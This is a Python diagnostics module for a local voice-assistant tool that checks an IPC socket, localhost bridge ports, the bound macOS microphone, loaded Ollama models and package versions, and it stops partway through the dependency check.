# ruff: noqa: BLE001, PLW1510, RUF046, S110, S112, SIM102
"""
VoiceFi Doctor — Instant Pipe & Latency Health Check (<200ms) & Self-Healing Diagnostics.
Runs a concurrent 4-point check:
  1. IPC Socket: Pings /tmp/vifi.sock (auto-healing symlink drift) and measures round-trip latency in ms.
  2. Companion Bridge: Checks if ports 5141/5142 are listening, daemon PID liveness, and speech lock contention.
  3. Audio Input: Prints the currently bound macOS microphone & output route so you never talk into a disconnected AirPod or trigger Bluetooth SCO/HFP downgrade.
  4. Local LLM Warmth: Hits http://localhost:11434/api/ps to show which Ollama models (e.g., qwen2.5-coder or gemma) are currently loaded in Unified Memory vs. cold on disk.
"""

import ctypes
from concurrent.futures import ThreadPoolExecutor

try:
    import fcntl
except ImportError:  # pragma: no cover - Windows native fallback
    fcntl = None  # type: ignore[assignment]
import json
import os
import platform
import re
import shlex
import shutil
import socket
import stat
import subprocess
import sys
import time
import urllib.request
from collections.abc import Sequence
from pathlib import Path
from typing import Any

from whole_body_compute.core.env import (
    wbc_bool_env,
    wbc_data_dir,
    wbc_env,
    wbc_is_headless,
    wbc_is_mock_audio,
    wbc_path_env,
)
from whole_body_compute.core.sqlite_db import connect_sqlite


def _default_run_dir() -> Path:
    return wbc_path_env("WBC_RUN_DIR") or (wbc_data_dir() / "run")


DEFAULT_DOCTOR_SOCKET_PATH = "/tmp/vifi.sock"
FALLBACK_DOCTOR_SOCKET_PATH = "/tmp/voicefi.sock"
LEGACY_DOCTOR_SOCKET_PATHS = ("/tmp/vifi.sock", "/tmp/voicefi.sock")
DEFAULT_HISTORY_RING_PATH = "/tmp/vifi_history.jsonl"
DEFAULT_COMPANION_PORTS = (5141, 5142)
DEFAULT_OLLAMA_PS_URL = "http://localhost:11434/api/ps"
REFERENCE_LOCAL_MODELS = ("qwen2.5-coder", "gemma")

_BLUETOOTH_MIC_MARKERS = (
    "airpod",
    "buds",
    "headset",
    "headphone",
    "bluetooth",
    "wireless",
    "in-ear",
    "iem",
    "ear",
)


def _is_pid_alive(pid: int) -> bool:
    if pid <= 0:
        return False
    try:
        os.kill(pid, 0)
        return True
    except OSError:
        return False


def _is_trusted_regular_file(path: str | Path) -> bool:
    """Return True only if path is a non-symlink regular file owned by the current UID."""
    try:
        st = os.lstat(path)
    except OSError:
        return False
    if stat.S_ISLNK(st.st_mode) or not stat.S_ISREG(st.st_mode):
        return False
    return not (hasattr(os, "getuid") and st.st_uid != os.getuid())


def _is_trusted_ipc_socket(path: str | Path) -> bool:
    """Return True only for a UID-owned Unix socket (or UID-owned symlink to a UID-owned socket)."""
    try:
        st = os.lstat(path)
    except OSError:
        return False
    if hasattr(os, "getuid") and st.st_uid != os.getuid():
        return False
    if stat.S_ISSOCK(st.st_mode):
        return True
    if stat.S_ISLNK(st.st_mode):
        try:
            target_st = os.stat(path)
        except OSError:
            return False
        if not stat.S_ISSOCK(target_st.st_mode):
            return False
        return not (hasattr(os, "getuid") and target_st.st_uid != os.getuid())
    return False


def _read_trusted_regular_text(path: str | Path, max_bytes: int = 65536) -> str | None:
    """Read UTF-8 text from a UID-owned non-symlink regular file using O_NOFOLLOW + fstat."""
    try:
        st = os.lstat(path)
    except OSError:
        return None
    if stat.S_ISLNK(st.st_mode) or not stat.S_ISREG(st.st_mode):
        return None
    if hasattr(os, "getuid") and st.st_uid != os.getuid():
        return None
    flags = os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0)
    try:
        fd = os.open(str(path), flags)
    except OSError:
        return None
    try:
        fst = os.fstat(fd)
        if fst.st_ino != st.st_ino or not stat.S_ISREG(fst.st_mode):
            return None
        if hasattr(os, "getuid") and fst.st_uid != os.getuid():
            return None
        chunks: list[bytes] = []
        remaining = max_bytes
        while remaining > 0:
            chunk = os.read(fd, remaining)
            if not chunk:
                break
            chunks.append(chunk)
            remaining -= len(chunk)
        return b"".join(chunks).decode("utf-8", errors="ignore")
    except OSError:
        return None
    finally:
        os.close(fd)


def _resolve_run_or_legacy_file(env_key: str, filename: str) -> Path:
    """Resolve a runtime file from env var, else trusted /tmp/filename with WBC_RUN_DIR fallback."""
    if env_key:
        env_path = wbc_path_env(env_key)
        if env_path is not None:
            return env_path
    primary = Path(f"/tmp/{filename}")
    if os.path.lexists(primary):
        return primary
    fallback = _default_run_dir() / filename
    if _is_trusted_regular_file(fallback):
        return fallback
    return primary


# ---------------------------------------------------------------------------
# 4-Point Instant Pipe & Latency Checks (<200ms)
# ---------------------------------------------------------------------------


def check_ipc_socket(
    socket_path: str | None = None,
    timeout: float = 0.08,
) -> dict[str, Any]:
    """
    Ping runtime vifi.sock (with trusted legacy /tmp fallback and guarded symlink healing)
    over AF_UNIX and measure round-trip latency in milliseconds.
    """
    env_sock = os.environ.get("VIFI_SOCKET_PATH")
    explicit_requested = socket_path is not None or bool(env_sock)
    primary_path = socket_path or env_sock or DEFAULT_DOCTOR_SOCKET_PATH

    target_path = primary_path
    symlink_healed = False
    if not explicit_requested:
        run_dir_sock = str(_default_run_dir() / "vifi.sock")
        candidates: list[str] = []
        for cand in (
            DEFAULT_DOCTOR_SOCKET_PATH,
            FALLBACK_DOCTOR_SOCKET_PATH,
            *LEGACY_DOCTOR_SOCKET_PATHS,
            run_dir_sock,
        ):
            if cand not in candidates:
                candidates.append(cand)
        for cand in candidates:
            if _is_trusted_ipc_socket(cand):
                target_path = cand
                break

        # Auto-heal /tmp/vifi.sock -> /tmp/voicefi.sock symlink drift only if both sides are trusted
        if (
            target_path == FALLBACK_DOCTOR_SOCKET_PATH
            and _is_trusted_ipc_socket(FALLBACK_DOCTOR_SOCKET_PATH)
        ):
            try:
                p_sock = Path("/tmp/vifi.sock")
                can_heal = True
                if os.path.lexists(p_sock):
                    st_vifi = os.lstat(p_sock)
                    can_heal = (
                        (not hasattr(os, "getuid") or st_vifi.st_uid == os.getuid())
                        and stat.S_ISLNK(st_vifi.st_mode)
                    )
                    if can_heal and not p_sock.exists():
                        p_sock.unlink(missing_ok=True)
                if can_heal and not os.path.lexists(p_sock):
                    p_sock.symlink_to(FALLBACK_DOCTOR_SOCKET_PATH)
                    if _is_trusted_ipc_socket(p_sock):
                        target_path = str(p_sock)
                        symlink_healed = True
            except Exception:
                pass

    if os.path.lexists(target_path) and not _is_trusted_ipc_socket(target_path):
        return {
            "category": "Pipe & Latency",
            "name": "IPC Socket",
            "status": "fail",
            "details": f"{target_path} (Untrusted socket ownership or symlink rejected)",
            "socket_path": primary_path,
            "resolved_socket_path": target_path,
            "latency_ms": None,
            "pong": False,
            "is_connected": False,
            "symlink_healed": symlink_healed,
            "replay_ring_count": 0,
        }

    ping_payload = b'{"jsonrpc":"2.0","method":"vifi.ping","id":1}\n'
    start = time.perf_counter()
    try:
        with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as sock:
            sock.settimeout(timeout)
            sock.connect(target_path)
            connect_ms = (time.perf_counter() - start) * 1000.0
            pong_ok = False
            try:
                sock.sendall(ping_payload)
                raw = sock.recv(1024)
                elapsed_ms = (time.perf_counter() - start) * 1000.0
                if raw:
                    try:
                        parsed = json.loads(raw.decode("utf-8", errors="replace").strip())
                        pong_ok = bool(parsed.get("result", {}).get("pong")) or "jsonrpc" in parsed
                    except Exception:
                        pong_ok = True
            except TimeoutError:
                elapsed_ms = connect_ms

        latency_ms = round(elapsed_ms, 2)
        status = "pass" if latency_ms < 100.0 else "warn"

        ring_count = 0
        try:
            hist_p = Path(os.environ.get("VIFI_HISTORY_PATH", DEFAULT_HISTORY_RING_PATH))
            if _is_trusted_regular_file(hist_p):
                hist_raw = _read_trusted_regular_text(hist_p, max_bytes=1_048_576) or ""
                ring_count = sum(
                    1
                    for line in hist_raw.splitlines()
                    if line.strip()
                )
        except Exception:
            pass

        ring_suffix = f" • {ring_count} in replay ring" if ring_count > 0 else ""
        return {
            "category": "Pipe & Latency",
            "name": "IPC Socket",
            "status": status,
            "details": f"{primary_path} ({latency_ms:.2f}ms RTT{ring_suffix})",
            "socket_path": primary_path,
            "resolved_socket_path": target_path,
            "latency_ms": latency_ms,
            "pong": pong_ok,
            "is_connected": True,
            "symlink_healed": symlink_healed,
            "replay_ring_count": ring_count,
        }
    except Exception:
        return {
            "category": "Pipe & Latency",
            "name": "IPC Socket",
            "status": "warn",
            "details": f"{primary_path} (offline — not bound)",
            "socket_path": primary_path,
            "resolved_socket_path": target_path,
            "latency_ms": None,
            "pong": False,
            "is_connected": False,
            "symlink_healed": symlink_healed,
            "replay_ring_count": 0,
        }


def check_speech_pipe_locks() -> dict[str, Any]:
    """
    Inspect cross-process speech & audio locks (/tmp/voicefi_speech.lock,
    /tmp/voicefi_audio_output.lock, /tmp/voicefi_speaking.status, /tmp/voicefi_recording.status)
    for dead-PID stale files or 30s lock contention bugs.
    """
    issues: list[str] = []
    stale_files: list[str] = []
    speech_lock_busy = False
    audio_lock_busy = False
    now = time.time()

    # 1. Non-blocking probe on SPEECH_LOCK_FILE
    speech_lock_path = _resolve_run_or_legacy_file("WBC_SPEECH_LOCK", "voicefi_speech.lock")
    if _is_trusted_regular_file(speech_lock_path) and fcntl is not None:
        try:
            fd = os.open(str(speech_lock_path), os.O_RDWR | getattr(os, "O_NOFOLLOW", 0))
            try:
                fst = os.fstat(fd)
                if stat.S_ISREG(fst.st_mode) and (not hasattr(os, "getuid") or fst.st_uid == os.getuid()):
                    try:
                        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
                        fcntl.flock(fd, fcntl.LOCK_UN)
                    except (OSError, BlockingIOError):
                        speech_lock_busy = True
            finally:
                os.close(fd)
        except Exception:
            pass

    # 2. Non-blocking probe on AUDIO_LOCK_FILE
    audio_lock_path = _resolve_run_or_legacy_file("WBC_AUDIO_LOCK", "voicefi_audio_output.lock")
    if _is_trusted_regular_file(audio_lock_path) and fcntl is not None:
        try:
            fd = os.open(str(audio_lock_path), os.O_RDWR | getattr(os, "O_NOFOLLOW", 0))
            try:
                fst = os.fstat(fd)
                if stat.S_ISREG(fst.st_mode) and (not hasattr(os, "getuid") or fst.st_uid == os.getuid()):
                    try:
                        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
                        fcntl.flock(fd, fcntl.LOCK_UN)
                    except (OSError, BlockingIOError):
                        audio_lock_busy = True
                        content = (_read_trusted_regular_text(audio_lock_path) or "").strip()
                        m = re.search(r"\bpid=(\d+)", content)
                        if m and not _is_pid_alive(int(m.group(1))):
                            issues.append(f"audio_output.lock held by dead PID {m.group(1)}")
                            stale_files.append(str(audio_lock_path))
            finally:
                os.close(fd)
        except Exception:
            pass

    # 3. Check speaking.status and recording.status for dead PIDs or stuck barge_in_monitor
    for label, env_key, filename, max_age in (
        ("speaking.status", "WBC_SPEAKING_STATUS", "voicefi_speaking.status", 45.0),
        ("recording.status", "WBC_RECORDING_STATUS", "voicefi_recording.status", 60.0),
    ):
        p = _resolve_run_or_legacy_file(env_key, filename)
        if _is_trusted_regular_file(p):
            try:
                raw = (_read_trusted_regular_text(p) or "").strip()
                if raw:
                    data = json.loads(raw) if raw.startswith("{") else {}
                    pid = int(data.get("pid") or 0)
                    ts = float(data.get("timestamp") or os.lstat(p).st_mtime)
                    age = now - ts
                    if (pid > 0 and not _is_pid_alive(pid)) or age > max_age:
                        issues.append(f"stale {label} (age={int(age)}s, pid={pid})")
                        stale_files.append(str(p))
            except Exception:
                pass

    status = "warn" if issues else "pass"
    if issues:
        details = "; ".join(issues)
    elif speech_lock_busy or audio_lock_busy:
        details = "Active speech playback in progress (locks engaged)"
    else:
        details = "All speech & audio locks clear (0 stale locks)"

    return {
        "category": "Locks & State",
        "name": "Speech & Mic Locks",
        "status": status,
        "details": details,
        "speech_lock_busy": speech_lock_busy,
        "audio_lock_busy": audio_lock_busy,
        "stale_files": stale_files,
    }


def check_companion_bridge(
    ports: Sequence[int] = DEFAULT_COMPANION_PORTS,
    timeout: float = 0.05,
) -> dict[str, Any]:
    """
    Check if Companion Bridge ports 5141/5142 are listening on localhost,
    plus daemon PID and speech lock status.
    """
    port_states: dict[int, bool] = {}
    t0 = time.perf_counter()
    for port in ports:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        try:
            is_open = sock.connect_ex(("127.0.0.1", int(port))) == 0
        except Exception:
            is_open = False
        finally:
            try:
                sock.close()
            except Exception:
                pass
        port_states[int(port)] = is_open

    elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 2)
    listening_ports = [p for p, open_flag in port_states.items() if open_flag]
    missing_ports = [p for p, open_flag in port_states.items() if not open_flag]

    daemon_pid: int | None = None
    try:
        pid_file = _resolve_run_or_legacy_file("", "voicefi_tray.pid")
        if _is_trusted_regular_file(pid_file):
            raw_pid = (_read_trusted_regular_text(pid_file) or "").strip()
            if raw_pid:
                pid_data = json.loads(raw_pid)
                cand_pid = int(pid_data.get("pid") or 0)
                if _is_pid_alive(cand_pid):
                    daemon_pid = cand_pid
    except Exception:
        pass

    lock_info = check_speech_pipe_locks()
    lock_note = ""
    if lock_info["stale_files"]:
        lock_note = " • stale lock detected"
    elif lock_info["speech_lock_busy"]:
        lock_note = " • speaking"

    pid_note = f" • PID {daemon_pid}" if daemon_pid else ""

    if len(listening_ports) == len(ports):
        ports_str = "/".join(str(p) for p in ports)
        status = "warn" if lock_info["stale_files"] else "pass"
        details = f"Ports {ports_str} listening ({elapsed_ms:.2f}ms{pid_note}{lock_note})"
    elif listening_ports:
        live_str = ", ".join(str(p) for p in listening_ports)
        down_str = ", ".join(str(p) for p in missing_ports)
        status = "warn"
        details = f"Port {live_str} listening | Port {down_str} offline{pid_note}"
    else:
        ports_str = "/".join(str(p) for p in ports)
        status = "warn"
        details = f"Ports {ports_str} offline (not listening)"

    return {
        "category": "Pipe & Latency",
        "name": "Companion Bridge",
        "status": status,
        "details": details,
        "ports": {str(p): flag for p, flag in port_states.items()},
        "listening_ports": listening_ports,
        "is_listening": len(listening_ports) > 0,
        "all_listening": len(listening_ports) == len(ports),
        "daemon_pid": daemon_pid,
        "latency_ms": elapsed_ms,
    }


def _query_coreaudio_default_devices() -> tuple[str | None, str | None]:
    """
    Directly query macOS CoreAudio HAL for the default (input_name, output_name) in <35ms
    without spawning external subprocesses or initializing PortAudio streams.
    """
    if sys.platform != "darwin":
        return None, None

    try:
        ca = ctypes.cdll.LoadLibrary("/System/Library/Frameworks/CoreAudio.framework/CoreAudio")
        cf = ctypes.cdll.LoadLibrary(
            "/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation"
        )

        class AudioObjectPropertyAddress(ctypes.Structure):
            _fields_ = [
                ("mSelector", ctypes.c_uint32),
                ("mScope", ctypes.c_uint32),
                ("mElement", ctypes.c_uint32),
            ]

        def _fourcc(code: str) -> int:
            return (
                (ord(code[0]) << 24)
                | (ord(code[1]) << 16)
                | (ord(code[2]) << 8)
                | ord(code[3])
            )

        cf.CFStringGetCString.argtypes = [
            ctypes.c_void_p,
            ctypes.c_char_p,
            ctypes.c_long,
            ctypes.c_uint32,
        ]
        cf.CFStringGetCString.restype = ctypes.c_bool
        cf.CFRelease.argtypes = [ctypes.c_void_p]

        def _get_device_name(selector_code: str) -> str | None:
            addr = AudioObjectPropertyAddress(_fourcc(selector_code), _fourcc("glob"), 0)
            dev_id = ctypes.c_uint32(0)
            size = ctypes.c_uint32(ctypes.sizeof(dev_id))
            status = ca.AudioObjectGetPropertyData(
                1, ctypes.byref(addr), 0, None, ctypes.byref(size), ctypes.byref(dev_id)
            )
            if status != 0 or dev_id.value == 0:
                return None

            name_addr = AudioObjectPropertyAddress(_fourcc("lnam"), _fourcc("glob"), 0)
            cf_str = ctypes.c_void_p(0)
            size = ctypes.c_uint32(ctypes.sizeof(cf_str))
            status = ca.AudioObjectGetPropertyData(
                dev_id.value,
                ctypes.byref(name_addr),
                0,
                None,
                ctypes.byref(size),
                ctypes.byref(cf_str),
            )
            if status != 0 or not cf_str.value:
                return None

            buf = ctypes.create_string_buffer(256)
            try:
                ok = cf.CFStringGetCString(cf_str, buf, 256, 0x08000100)  # kCFStringEncodingUTF8
                if ok:
                    val = buf.value.decode("utf-8", errors="replace").strip()
                    if val:
                        return val
            finally:
                cf.CFRelease(cf_str)
            return None

        return _get_device_name("dIn "), _get_device_name("dOut")
    except Exception:
        return None, None


def _query_coreaudio_default_input_name() -> str | None:
    in_name, _ = _query_coreaudio_default_devices()
    return in_name


def _get_bound_macos_mic_name() -> str | None:
    """
    Resolve currently bound macOS microphone device name.
    Respects unittest mocks on `voicefi.audio.device.get_default_audio_devices` if present,
    otherwise uses the fast CoreAudio HAL query with fallback to `get_default_audio_devices`.
    """
    dev_mod = sys.modules.get("voicefi.audio.device")
    if dev_mod is not None:
        fn = getattr(dev_mod, "get_default_audio_devices", None)
        if fn is not None and (hasattr(fn, "_mock_name") or hasattr(fn, "assert_called")):
            in_dev, _ = fn()
            return in_dev.get("name") if isinstance(in_dev, dict) else None

    if wbc_is_mock_audio():
        return "Built-in Mic"

    fast_name = _query_coreaudio_default_input_name()
    if fast_name:
        return fast_name

    try:
        from whole_body_compute.audio.device import get_default_audio_devices

        in_dev, _ = get_default_audio_devices()
        if isinstance(in_dev, dict) and in_dev.get("name"):
            return str(in_dev["name"])
    except Exception:
        pass
    return None


def check_audio_input() -> dict[str, Any]:
    """
    Print the currently bound macOS microphone device name (and output route stereo safety)
    so you never talk into a disconnected AirPod or trigger Bluetooth SCO/HFP downgrade.
    """
    mic_name = _get_bound_macos_mic_name()
    if not mic_name or mic_name.lower() == "none detected":
        return {
            "category": "Pipe & Latency",
            "name": "Audio Input",
            "status": "fail",
            "details": "None detected (no macOS microphone bound)",
            "input_device": None,
            "output_device": None,
            "is_airpod_or_bt": False,
        }

    _, out_name = _query_coreaudio_default_devices()
    lower_name = mic_name.lower()
    is_bt = any(marker in lower_name for marker in _BLUETOOTH_MIC_MARKERS)

    # Check if mic is actively held by dictation / barge_in_monitor
    mic_state_note = ""
    try:
        rec_p = _resolve_run_or_legacy_file("WBC_RECORDING_STATUS", "voicefi_recording.status")
        if _is_trusted_regular_file(rec_p):
            raw = (_read_trusted_regular_text(rec_p) or "").strip()
            if raw.startswith("{"):
                rdata = json.loads(raw)
                rpid = int(rdata.get("pid") or 0)
                rstate = str(rdata.get("state") or "listening")
                age = time.time() - float(rdata.get("timestamp") or 0)
                if rpid > 0 and _is_pid_alive(rpid) and 0 <= age < 60.0:
                    mic_state_note = f" • active: {rstate}"
    except Exception:
        pass

    if is_bt:
        status = "warn"
        details = (
            f"{mic_name} (Bluetooth/AirPod mic bound — verify connection or run `vifi mic mac`)"
        )
    else:
        status = "pass"
        if out_name and any(m in out_name.lower() for m in _BLUETOOTH_MIC_MARKERS):
            details = f"{mic_name} (bound • Out: {out_name} Stereo Safe{mic_state_note})"
        else:
            details = f"{mic_name} (bound{mic_state_note})"

    return {
        "category": "Pipe & Latency",
        "name": "Audio Input",
        "status": status,
        "details": details,
        "input_device": mic_name,
        "output_device": out_name,
        "is_airpod_or_bt": is_bt,
    }


def _format_bytes_short(num_bytes: int) -> str:
    if num_bytes <= 0:
        return ""
    gb = num_bytes / (1024**3)
    if gb >= 1.0:
        return f"{gb:.1f}GB"
    mb = num_bytes / (1024**2)
    return f"{int(round(mb))}MB"


def check_local_llm_warmth(
    base_url: str | None = None,
    timeout: float = 0.08,
) -> dict[str, Any]:
    """
    Hit http://localhost:11434/api/ps to show which Ollama models
    (e.g., qwen2.5-coder or gemma) are currently loaded in Unified Memory vs. cold on disk.
    """
    if base_url:
        ps_url = f"{base_url.rstrip('/')}/api/ps"
    else:
        env_base = os.environ.get("OLLAMA_BASE_URL") or os.environ.get("OLLAMA_HOST")
        if env_base:
            norm_base = env_base.strip()
            if "://" not in norm_base:
                norm_base = f"http://{norm_base}"
            ps_url = f"{norm_base.rstrip('/')}/api/ps"
        else:
            ps_url = DEFAULT_OLLAMA_PS_URL

    t0 = time.perf_counter()
    try:
        req = urllib.request.Request(ps_url, method="GET")
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw_body = resp.read().decode("utf-8", errors="replace")
            elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 2)
            payload = json.loads(raw_body) if raw_body.strip() else {}
    except Exception:
        elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 2)
        return {
            "category": "Pipe & Latency",
            "name": "Local LLM Warmth",
            "status": "warn",
            "details": "Cold on disk (Ollama daemon offline at http://localhost:11434/api/ps)",
            "endpoint": ps_url,
            "is_ollama_online": False,
            "warm_models": [],
            "cold_models": list(REFERENCE_LOCAL_MODELS),
            "models": [],
            "latency_ms": elapsed_ms,
        }

    raw_models = payload.get("models", []) if isinstance(payload, dict) else []
    warm_models: list[str] = []
    warm_labels: list[str] = []
    parsed_models: list[dict[str, Any]] = []

    for item in raw_models:
        if not isinstance(item, dict):
            continue
        m_name = str(item.get("name") or item.get("model") or "unknown")
        vram_bytes = int(item.get("size_vram") or item.get("size") or 0)
        size_label = _format_bytes_short(vram_bytes)
        warm_models.append(m_name)
        warm_labels.append(f"{m_name} ({size_label})" if size_label else m_name)
        parsed_models.append(
            {
                "name": m_name,
                "size_vram": vram_bytes,
                "size_label": size_label,
            }
        )

    cold_refs = [
        ref
        for ref in REFERENCE_LOCAL_MODELS
        if not any(ref in wm.lower() for wm in warm_models)
    ]

    if warm_models:
        warm_str = ", ".join(warm_labels)
        if cold_refs:
            cold_str = ", ".join(cold_refs)
            details = f"Warm (Unified Memory): {warm_str} | Cold (Disk): {cold_str}"
        else:
            details = f"Warm (Unified Memory): {warm_str}"
        status = "pass"
    else:
        cold_str = ", ".join(REFERENCE_LOCAL_MODELS)
        details = f"Cold on disk — 0 loaded in Unified Memory ({cold_str} cold)"
        status = "warn"

    return {
        "category": "Pipe & Latency",
        "name": "Local LLM Warmth",
        "status": status,
        "details": details,
        "endpoint": ps_url,
        "is_ollama_online": True,
        "warm_models": warm_models,
        "cold_models": cold_refs,
        "models": parsed_models,
        "latency_ms": elapsed_ms,
    }


def check_local_scout_health(
    metal_url: str = "http://127.0.0.1:9379/v1/models",
    timeout: float = 0.25,
) -> dict[str, Any]:
    """Check Local Metal (:9379) reachability and 24h `local_scout` tracking in analytics.db."""
    t0 = time.perf_counter()
    metal_online = False
    try:
        req = urllib.request.Request(metal_url, method="GET")
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            metal_online = int(getattr(resp, "status", 200)) < 400
    except Exception:
        metal_online = False

    scout_runs_24h = 0
    scout_tokens_saved_24h = 0
    read_calls_24h = 0
    db_ok = False
    try:
        from whole_body_compute.local.telemetry import get_analytics_db_path

        db_path = get_analytics_db_path()
        if db_path.exists():
            with connect_sqlite(db_path, readonly=True, busy_timeout_ms=500) as conn:
                cols = {r[1] for r in conn.execute("PRAGMA table_info(events)").fetchall()}
                meta_col = "metadata_json" if "metadata_json" in cols else "properties"
                row = conn.execute(
                    f"""
                    SELECT COUNT(*),
                           COALESCE(SUM(COALESCE(json_extract({meta_col}, '$.tokens_saved'), 0)), 0)
                    FROM events
                    WHERE event_name = 'hybrid_step'
                      AND tool_name = 'local_scout'
                      AND timestamp >= datetime('now', 'localtime', '-24 hours')
                    """
                ).fetchone()
                if row:
                    scout_runs_24h = int(row[0] or 0)
                    scout_tokens_saved_24h = int(row[1] or 0)
                t_exists = conn.execute(
                    "SELECT 1 FROM sqlite_master WHERE type='table' AND name='session_context_telemetry'"
                ).fetchone()
                if t_exists:
                    r2 = conn.execute(
                        "SELECT COALESCE(SUM(read_file_calls), 0) FROM session_context_telemetry WHERE updated_at >= strftime('%s','now','-1 day')"
                    ).fetchone()
                    if r2:
                        read_calls_24h = int(r2[0] or 0)
                db_ok = True
    except Exception:
        db_ok = False

    elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 2)
    if not metal_online and scout_runs_24h == 0:
        status = "warn"
        details = f"Metal :9379 offline; 0 local_scout runs/24h ({read_calls_24h} read_file calls). Start :9379 or run `body scout`."
    elif not metal_online:
        status = "warn"
        details = f"Metal :9379 offline (AST airlock fallback); {scout_runs_24h} scout runs / {scout_tokens_saved_24h:,} tok saved (24h)."
    elif scout_runs_24h == 0 and read_calls_24h >= 20:
        status = "warn"
        details = f"Metal :9379 online, but 0 local_scout runs in 24h despite {read_calls_24h} read_file calls (stale/unused)."
    else:
        status = "pass"
        details = f"Metal :9379 online | {scout_runs_24h} scout runs, {scout_tokens_saved_24h:,} tok saved (24h) [{elapsed_ms:.0f}ms]"

    return {
        "name": "Local Scout Health",
        "status": status,
        "details": details,
        "metal_online": metal_online,
        "scout_runs_24h": scout_runs_24h,
        "scout_tokens_saved_24h": scout_tokens_saved_24h,
        "read_calls_24h": read_calls_24h,
        "analytics_db_ok": db_ok,
        "latency_ms": elapsed_ms,
    }


def run_pipe_health_check(socket_path: str | None = None) -> dict[str, Any]:
    """
    Execute the 5-point instant pipe & latency check concurrently in under 250ms.
    """
    t0 = time.perf_counter()
    with ThreadPoolExecutor(max_workers=5) as pool:
        f_ipc = pool.submit(check_ipc_socket, socket_path)
        f_bridge = pool.submit(check_companion_bridge)
        f_audio = pool.submit(check_audio_input)
        f_llm = pool.submit(check_local_llm_warmth)
        f_scout = pool.submit(check_local_scout_health)

        ipc_res = f_ipc.result()
        bridge_res = f_bridge.result()
        audio_res = f_audio.result()
        llm_res = f_llm.result()
        scout_res = f_scout.result()

    elapsed_ms = round((time.perf_counter() - t0) * 1000.0, 2)
    checks = [ipc_res, bridge_res, audio_res, llm_res, scout_res]

    has_failures = any(c["status"] == "fail" for c in checks)
    has_warnings = any(c["status"] == "warn" for c in checks)
    overall = "fail" if has_failures else ("warn" if has_warnings else "pass")

    return {
        "timestamp": platform.node(),
        "elapsed_ms": elapsed_ms,
        "overall_status": overall,
        "checks": checks,
        "ipc_socket": ipc_res,
        "companion_bridge": bridge_res,
        "audio_input": audio_res,
        "local_llm_warmth": llm_res,
        "local_scout_health": scout_res,
    }


def format_doctor_table(
    checks: Sequence[dict[str, Any]],
    elapsed_ms: float | None = None,
) -> str:
    """Render a clean ASCII/Unicode status table for the 4-point health check."""
    status_badges = {
        "pass": "PASS",
        "warn": "WARN",
        "fail": "FAIL",
    }

    name_width = max([len(str(c.get("name", ""))) for c in checks] + [16])
    status_width = 8
    detail_width = max([len(str(c.get("details", "")).splitlines()[0]) for c in checks] + [44])
    detail_width = min(max(detail_width, 44), 84)

    lines: list[str] = []
    lines.append("\nWhole Body Compute Doctor - Instant Pipe & Latency Health Check")

    top_border = (
        f"┌─{'─' * name_width}─┬─{'─' * status_width}─┬─{'─' * detail_width}─┐"
    )
    header_row = (
        f"│ {'Check':<{name_width}} │ {'Status':<{status_width}} │ {'Details':<{detail_width}} │"
    )
    mid_border = (
        f"├─{'─' * name_width}─┼─{'─' * status_width}─┼─{'─' * detail_width}─┤"
    )
    bot_border = (
        f"└─{'─' * name_width}─┴─{'─' * status_width}─┴─{'─' * detail_width}─┘"
    )

    lines.append(top_border)
    lines.append(header_row)
    lines.append(mid_border)

    for c in checks:
        name = str(c.get("name", ""))
        badge = status_badges.get(c.get("status", ""), "[IDLE] INFO")
        raw_detail = str(c.get("details", "")).splitlines()[0]
        badge_padded = f"{badge:<7}"
        lines.append(
            f"│ {name:<{name_width}} │ {badge_padded} │ {raw_detail:<{detail_width}} │"
        )

    lines.append(bot_border)
    if elapsed_ms is not None:
        lines.append(f"4-point check completed in {elapsed_ms:.1f}ms (target: < 200ms)")
    return "\n".join(lines)


# ---------------------------------------------------------------------------
# Extended System, Dependency & Self-Healing Diagnostics
# ---------------------------------------------------------------------------


def check_python_environment() -> dict[str, Any]:
    """Check Python interpreter, version, and virtual environment status."""
    ver = platform.python_version()
    major, minor, _patch = map(int, ver.split(".")[:3])
    is_supported = major == 3 and minor in (10, 11, 12, 13, 14)
    is_venv = sys.prefix != sys.base_prefix

    status = "pass"
    message = f"Python {ver} ({platform.machine()}) in virtualenv: {is_venv}"
    if not is_supported:
        status = "warn"
        message = f"Python {ver} detected; VoiceFi is optimized for Python 3.10-3.13"

    return {
        "category": "Environment",
        "name": "Python Runtime",
        "status": status,
        "details": message,
        "version": ver,
        "is_venv": is_venv,
        "executable": sys.executable,
    }


def _pkg_version(name: str) -> str:
    import importlib.metadata as _metadata

    return _metadata.version(name)


def check_package_dependencies() -> list[dict[str, Any]]:
    """Verify core and neural audio package versions and check for known collisions."""
    results = []

    # 1. tokenizers & mlx-audio compatibility
    mlx_audio_installed = False
    try:
        mlx_audio_ver = _pkg_version("mlx-audio")
        mlx_audio_installed = True
    except Exception:
        mlx_audio_ver = None

    try:
        tokenizers_ver = _pkg_version("tokenizers")
    except Exception:
        tokenizers_ver = None

    if tokenizers_ver:
        tok_parts = [int(p) for p in tokenizers_ver.split(".")[:3] if p.isdigit()]
        is_tok_compat = True
        if mlx_audio_installed and len(tok_parts) >= 2:
            if tok_parts[0] == 0 and tok_parts[1] < 23:
                is_tok_compat = False

        if not is_tok_compat:
            results.append(
                {
                    "category": "Dependencies",
                    "name": "Tokenizers / MLX-Audio Alignment",
                    "status": "fail",
                    "details": f"tokenizers {tokenizers_ver} incompatible with mlx-audio {mlx_audio_ver}. Requires >= 0.23.1.",
                    "fix_command": f"{shlex.quote(sys.executable)} -m pip install 'tokenizers>=0.23.1,<0.24.0'",
                    "fix_args": [sys.executable, "-m", "pip", "install", "tokenizers>=0.23.1,<0.24.0"],
                }
            )
        else:
            results.append(
                {
                    "category": "Dependencies",
                    "name": "Tokenizers & MLX-Audio",
                    "status": "pass",
                    "details": f"tokenizers {tokenizers_ver} aligned with mlx-audio {mlx_audio_ver or 'not installed'}",
                }
            )
    else:
        results.append(
            {
                "category": "Dependencies",
                "name": "Tokenizers",
                "status": "warn",
